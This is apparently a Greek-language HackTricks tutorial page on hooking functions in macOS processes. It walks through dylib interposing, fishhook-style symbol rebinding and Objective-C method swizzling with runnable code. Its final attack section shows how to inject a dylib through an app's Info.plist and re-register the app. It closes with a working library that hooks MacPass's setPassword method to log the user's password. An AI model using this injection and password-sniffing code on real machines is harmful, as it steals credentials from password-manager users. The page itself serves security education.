# <span class="translation-source-anchor" id="macos-function-hooking"></span>Παρεμβολή συναρτήσεων στο macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>Παρεμβολή συναρτήσεων

Δημιουργήστε ένα **dylib** με μια ενότητα **`__interpose` (`__DATA___interpose`)** (ή μια ενότητα με τη σημαία **`S_INTERPOSING`**) που περιέχει πλειάδες από **δείκτες συναρτήσεων** που αναφέρονται στις **αρχικές** και τις **αντικαταστάτριες** συναρτήσεις.

Στη συνέχεια, **εισαγάγετε** τη dylib με το **`DYLD_INSERT_LIBRARIES`** (η παρεμβολή πρέπει να γίνει πριν φορτωθεί η κύρια εφαρμογή). Προφανώς, [ισχύουν και εδώ οι **περιορισμοί** που επιβάλλονται στη χρήση του **`DYLD_INSERT_LIBRARIES`** ](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>Παρεμβολή της printf

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> Η μεταβλητή περιβάλλοντος **`DYLD_PRINT_INTERPOSING`** μπορεί να χρησιμοποιηθεί για τον εντοπισμό σφαλμάτων στην παρεμβολή και εκτυπώνει τη διαδικασία παρεμβολής.

Σημειώστε επίσης ότι η **παρεμβολή γίνεται μεταξύ της διεργασίας και των φορτωμένων βιβλιοθηκών**· δεν λειτουργεί με την κοινόχρηστη κρυφή μνήμη βιβλιοθηκών.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>Δυναμική παρεμβολή

Τώρα είναι επίσης δυνατή η δυναμική παρεμβολή σε μια συνάρτηση με τη χρήση της συνάρτησης **`dyld_dynamic_interpose`**. Αυτό επιτρέπει την **προγραμματιστική** παρεμβολή σε μια συνάρτηση κατά τον **χρόνο εκτέλεσης** , αντί να γίνεται μόνο από την **αρχή**.

Αρκεί να καθοριστούν οι **πλειάδες** της **συνάρτησης που θα αντικατασταθεί και της συνάρτησης αντικατάστασης** .

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>Ανασύνδεση πίνακα εισαγωγών (τύπου fishhook)

Αν έχετε ήδη τη δυνατότητα εκτέλεσης κώδικα **μέσα στη διεργασία** και θέλετε να κάνετε hook σε μια **εισαγόμενη συνάρτηση C** χωρίς να επανεκκινήσετε τον στόχο, ένα πολύ συνηθισμένο βασικό εργαλείο είναι η **ανασύνδεση συμβόλων** (που έγινε δημοφιλής χάρη στο **`fishhook`**).

Αντί να χρησιμοποιεί την ενότητα **`__interpose`** , αυτή η τεχνική διατρέχει τα μεταδεδομένα Mach-O (`__LINKEDIT` -> πίνακας έμμεσων συμβόλων -> `__la_symbol_ptr` / `__nl_symbol_ptr`) και **αντικαθιστά την υποδοχή εισαγωγής** που χρησιμοποιεί η τρέχουσα εικόνα. Αυτό είναι πολύ χρήσιμο για hook σε συναρτήσεις μιας **ήδη εκτελούμενης** διεργασίας ή για hook σε **μία μόνο εικόνα** με τη **`rebind_symbols_image`**.<sup>[[2]](#references)</sup>

> [!TIP]
> Αυτό επηρεάζει μόνο τις κλήσεις που περνούν πράγματι από έναν **δείκτη εισαγωγής**. Αν η συνάρτηση-στόχος **καλείται απευθείας μέσα στην ίδια εικόνα**, δεν υπάρχει υποδοχή εισαγωγής για επανεγγραφή, επομένως αυτή η τεχνική δεν θα εντοπίσει το συγκεκριμένο σημείο κλήσης.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

Στις πρόσφατες εκδόσεις του macOS, πολλοί στόχοι ανασύνδεσης δεν βρίσκονται πλέον σε εγγράψιμες σελίδες **`__DATA`** . Τα εργαλεία ανασύνδεσης συνήθως χρειάζεται να κάνουν προσωρινά εγγράψιμη την ενότητα **`__DATA_CONST`** πριν επιδιορθώσουν τον δείκτη. Επιπλέον, σε Apple Silicon / **`arm64e`** , θα πρέπει να περιμένετε αυθεντικοποιημένους δείκτες και πρόσθετο επίπεδο έμμεσης αναφοράς στο **`__AUTH_CONST.__auth_got`**, επομένως ένα εργαλείο ανασύνδεσης που σαρώνει μόνο τις κλασικές ενότητες δεικτών συμβόλων lazy/non-lazy ενδέχεται να παραλείψει ορισμένα σημεία κλήσης.<sup>[[3]](#references)</sup>

> [!CAUTION]
> Το ABI **`arm64e`** χρησιμοποιεί **Αυθεντικοποίηση Δεικτών (PAC)** για πολλούς δείκτες συναρτήσεων. Οι τυφλές εγγραφές δεικτών που λειτουργούσαν παλαιότερα σε Intel μπορούν να προκαλέσουν προβλήματα σε ένα σημείο κλήσης στο Apple Silicon. Όταν γράφετε το δικό σας εργαλείο ανασύνδεσης ή inline hook, να είστε έτοιμοι να χρησιμοποιήσετε βοηθητικές συναρτήσεις **`<ptrauth.h>`** όπως τις **`ptrauth_sign_unauthenticated`** ή την **`ptrauth_auth_and_resign`** και να κάνετε ειδικά δοκιμές σε στόχους **`arm64e`** .

Για περισσότερες λεπτομέρειες σχετικά με τα **`__AUTH`**, **`__AUTH_CONST`** και **`__auth_got`**, δείτε [αυτή τη σελίδα](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md).

## <span class="translation-source-anchor" id="method-swizzling"></span>Swizzling μεθόδων

Στην Objective-C, μια μέθοδος καλείται ως εξής: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

Χρειάζονται το **αντικείμενο**, η **μέθοδος** και οι **παράμετροι**. Και όταν καλείται μια μέθοδος, **στέλνεται ένα μήνυμα** με τη συνάρτηση **`objc_msgSend`**: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

Το αντικείμενο είναι το **`someObject`**, η μέθοδος είναι η **`@selector(method1p1:p2:)`** και τα ορίσματα είναι τα **value1**, **value2**.

Ακολουθώντας τις δομές των αντικειμένων, είναι δυνατό να φτάσουμε σε έναν **πίνακα μεθόδων** , όπου **βρίσκονται** τα **ονόματα** και οι **δείκτες** προς τον κώδικα των μεθόδων.<sup>[[1]](#references)</sup>

> [!CAUTION]
> Σημειώστε ότι, επειδή οι μέθοδοι και οι κλάσεις προσπελαύνονται με βάση τα ονόματά τους, αυτές οι πληροφορίες αποθηκεύονται στο δυαδικό αρχείο, επομένως είναι δυνατή η ανάκτησή τους με `otool -ov </path/bin>` ή [`class-dump </path/bin>`](https://github.com/nygard/class-dump)

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>Πρόσβαση στις ακατέργαστες μεθόδους

Είναι δυνατή η πρόσβαση σε πληροφορίες των μεθόδων, όπως το όνομα, ο αριθμός των παραμέτρων ή η διεύθυνση, όπως στο ακόλουθο παράδειγμα:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>Swizzling μεθόδων με method_exchangeImplementations

Η συνάρτηση **`method_exchangeImplementations`** επιτρέπει να **αλλάξετε** τη **διεύθυνση** της **υλοποίησης** της **μίας συνάρτησης με την άλλη**.

> [!CAUTION]
> Έτσι, όταν καλείται μια συνάρτηση, **εκτελείται η άλλη**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> Σε αυτήν την περίπτωση, αν ο **κώδικας υλοποίησης της νόμιμης** μεθόδου **επαληθεύει** το **όνομα** της **μεθόδου** , θα μπορούσε να **εντοπίσει** αυτό το swizzling και να εμποδίσει την εκτέλεσή του.
>
> Η ακόλουθη τεχνική δεν έχει αυτόν τον περιορισμό.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>Swizzling μεθόδων με method_setImplementation

Η προηγούμενη μορφή είναι παράξενη, επειδή αλλάζετε μεταξύ τους τις υλοποιήσεις δύο μεθόδων. Χρησιμοποιώντας τη συνάρτηση **`method_setImplementation`** , μπορείτε να **αλλάξετε** την **υλοποίηση** μιας **μεθόδου με την υλοποίηση της άλλης**.

Απλώς θυμηθείτε να **αποθηκεύσετε τη διεύθυνση της υλοποίησης της αρχικής μεθόδου** , αν πρόκειται να την καλέσετε από τη νέα υλοποίηση, πριν την αντικαταστήσετε, επειδή αργότερα θα είναι πολύ πιο δύσκολο να εντοπίσετε αυτήν τη διεύθυνση.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Μεθοδολογία επιθέσεων με hooking

Σε αυτήν τη σελίδα συζητήθηκαν διάφοροι τρόποι για το hooking συναρτήσεων. Ωστόσο, απαιτούσαν **την εκτέλεση κώδικα μέσα στη διεργασία-στόχο**.

Για να γίνει αυτό, η ευκολότερη τεχνική είναι η έγχυση ενός [Dyld μέσω μεταβλητών περιβάλλοντος ή μέσω υποκλοπής](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md). Ωστόσο, υποθέτω ότι αυτό θα μπορούσε επίσης να γίνει μέσω [έγχυσης διεργασίας Dylib](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port).

Ωστόσο, και οι δύο επιλογές **περιορίζονται** σε **μη προστατευμένα** δυαδικά αρχεία/διεργασίες. Εξετάστε κάθε τεχνική για να μάθετε περισσότερα σχετικά με τους περιορισμούς της.

Ωστόσο, μια επίθεση μέσω υποκλοπής συναρτήσεων είναι πολύ συγκεκριμένη: ο εισβολέας θα το κάνει αυτό για να **υποκλέψει ευαίσθητες πληροφορίες από το εσωτερικό μιας διεργασίας** (διαφορετικά, θα έκανε απλώς επίθεση έγχυσης διεργασίας). Και αυτές οι ευαίσθητες πληροφορίες ενδέχεται να βρίσκονται σε εφαρμογές που έχει κατεβάσει ο χρήστης, όπως το MacPass.

Επομένως, ο τρόπος δράσης του εισβολέα θα ήταν είτε να εντοπίσει μια ευπάθεια είτε να αφαιρέσει την υπογραφή της εφαρμογής, να εισαγάγει τη μεταβλητή περιβάλλοντος **`DYLD_INSERT_LIBRARIES`** μέσω του Info.plist της εφαρμογής, προσθέτοντας κάτι σαν το εξής:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

και στη συνέχεια να **καταχωρίσει ξανά** την εφαρμογή:

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

Προσθέστε σε αυτήν τη βιβλιοθήκη τον κώδικα υποκλοπής για την εξαγωγή των πληροφοριών: κωδικοί πρόσβασης, μηνύματα...

> [!CAUTION]
> Σημειώστε ότι στις νεότερες εκδόσεις του macOS, αν **αφαιρέσετε την υπογραφή** του δυαδικού αρχείου της εφαρμογής και αυτό είχε εκτελεστεί προηγουμένως, το macOS **δεν θα εκτελεί πλέον την εφαρμογή** .

#### <span class="translation-source-anchor" id="library-example"></span>Παράδειγμα βιβλιοθήκης

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Ανακάτεμα μεθόδων - NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: Μια βιβλιοθήκη που απλοποιεί τη διαδικασία δυναμικής επανασύνδεσης συμβόλων σε δυαδικά αρχεία Mach-O](https://github.com/facebook/fishhook)
- [3] [Έλεγχος ταυτότητας δεικτών — Τεκμηρίωση Clang](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


